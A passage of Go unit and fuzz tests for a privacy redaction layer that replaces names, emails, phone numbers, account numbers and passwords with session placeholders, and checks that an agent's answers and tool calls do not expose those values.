		`{"password":"` + email + `_first"}`:      "_first",
		"I'd use " + email + "_first":             "_first",
	} {
		if out, err := s.RedactAnswer(ctx, text); err != nil || strings.Contains(out, gone) {
			t.Errorf("%q became %q, %v", text, out, err)
		}
	}
	for _, text := range []string{person + "_first", person + "_last_spelled", email + "_domain", person + "s", "(" + person + ")", `Person\_` + strings.TrimPrefix(person, "Person_")} {
		if out, err := s.RedactAnswer(ctx, text); err != nil || out != text {
			t.Errorf("%q became %q, %v", text, out, err)
		}
	}
}

// A label before a placeholder doesn't make the placeholder a value, which a tool that
// may have none would then get.
func TestALabelledPlaceholderIsStillRefused(t *testing.T) {
	ctx := context.Background()
	s := newSession(t, func(c *Config) { c.Tool = func(string) ToolAction { return RefuseArgs } })
	asked, err := s.Redact(ctx, "password: hunter2!")
	if err != nil {
		t.Fatal(err)
	}
	secret := strings.TrimPrefix(asked, "password: ")
	for _, form := range []string{"", "_spelled", "_length"} {
		if _, err := s.RedactAnswer(ctx, `{"password":"`+secret+form+`"}`); err != nil {
			t.Fatal(err)
		}
		if err := s.CheckToolCall(ctx, afagent.ToolCall{Name: "search", Arguments: `{"q":"` + secret + form + `"}`}); err == nil {
			t.Errorf("the call with %q was made", form)
		}
	}
}

// A form is part of its placeholder, also where all of a field is one, or a contact's
// name is the same word.
func TestRedactAnswerKeepsForms(t *testing.T) {
	ctx := context.Background()
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Ana Ruiz", "First Novak")} })
	person, err := s.Redact(ctx, "Ana Ruiz")
	if err != nil {
		t.Fatal(err)
	}
	for _, typed := range []string{"meet first novak and First", "password: " + person + "_first"} {
		if _, err := s.Redact(ctx, typed); err != nil {
			t.Fatal(err)
		}
	}
	for _, text := range []string{"Hi " + person + "_first", `{"a":"` + person + `_first"}`, person + "_first"} {
		if out, err := s.RedactAnswer(ctx, text); err != nil || out != text {
			t.Errorf("%q became %q, %v", text, out, err)
		}
	}
}

// Reading a long answer takes time in step with its length.
func TestLongAnswersAreReadFast(t *testing.T) {
	s := newSession(t)
	ctx := context.Background()
	asked, err := s.Redact(ctx, "bo@mail.test")
	if err != nil {
		t.Fatal(err)
	}
	took := func(n int) time.Duration {
		text := strings.Repeat(asked+" ana@mail.test ", n)
		start := time.Now()
		if _, err := s.RedactAnswer(ctx, text); err != nil {
			t.Fatal(err)
		}
		return time.Since(start)
	}
	took(2000)
	if short, long := took(2500), took(40000); long > 80*short+time.Second {
		t.Errorf("16 times the text took %v, before %v", long, short)
	}
}

// A known value that Redact hides in a text isn't left by RedactAnswer either.
func FuzzAnswersHideWhatQuestionsHide(f *testing.F) {
	values := []string{"4155550123", "735192", "123456-7890", "ana@mail.test", "Ruiz", "hunter2!", "Secret_123456", "First", "Card"}
	for _, v := range values {
		for _, form := range []string{"%s", "Phone_%s", "Person_%s_first", "password: Secret_%s", `{"a":"Account_%s"}`, `{"Card_%s":["x"]}`, "text_%s_last_spelled", `Email\_%s`} {
			f.Add(fmt.Sprintf(form, v), "see "+fmt.Sprintf(form, v))
		}
	}
	// @P and @E are placeholders of the session.
	for _, text := range []string{"@P_First", "x@P_first", "@E_First", "@E_First Novak", `{"a":"@P_last_spelled"}`, "in@P735192", "password: @E_first", "@P@E_Card"} {
		f.Add(text, "password: "+text)
	}
	f.Fuzz(func(t *testing.T, text, typed string) {
		ctx := context.Background()
		both := func(answer bool) string {
			s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Ana Ruiz", "First Novak", "Bo Card")} })
			for _, before := range []string{"Call +1 415-555-0123", "account number: 735192", "account number: 123456-7890", "ana@mail.test", "Ana Ruiz", "First Novak", "Bo Card", "password: hunter2!", "password: Secret_123456", typed} {
				if _, err := s.Redact(ctx, before); err != nil {
					t.Skip()
				}
			}
			person, _ := s.Redact(ctx, "Ana Ruiz")
			email, _ := s.Redact(ctx, "ana@mail.test")
			text := strings.NewReplacer("@P", person, "@E", email).Replace(text)
			read := s.Redact
			if answer {
				read = s.RedactAnswer
			}
			out, err := read(ctx, text)
			if err != nil {
				t.Skip()
			}
			if answer {
				// What a person sees as a value isn't left in the text: "_First" is part of it.
				s.mu.Lock()
				defer s.mu.Unlock()
				own := s.own(out)
				for _, o := range slices.Backward(own) {
					out = out[:o.start] + " " + out[o.end:]
				}
			}
			return out
		}
		question, answer := both(false), both(true)
		// Glued to a letter or a digit it is another word, which a question only hides if it
		// looks like a placeholder.
		left := func(text, v string) bool {
			for at := 0; ; at++ {
				i := strings.Index(text[at:], v)
				if i < 0 {
					return false
				}
				if at += i; bounded(text, at, at+len(v)) {
					return true
				}
			}
		}
		for _, v := range values {
			if left(answer, v) && !strings.Contains(question, v) {
				t.Errorf("%q after %q: %q is hidden in the question %q and left in the answer %q", text, typed, v, question, answer)
			}
		}
	})
}
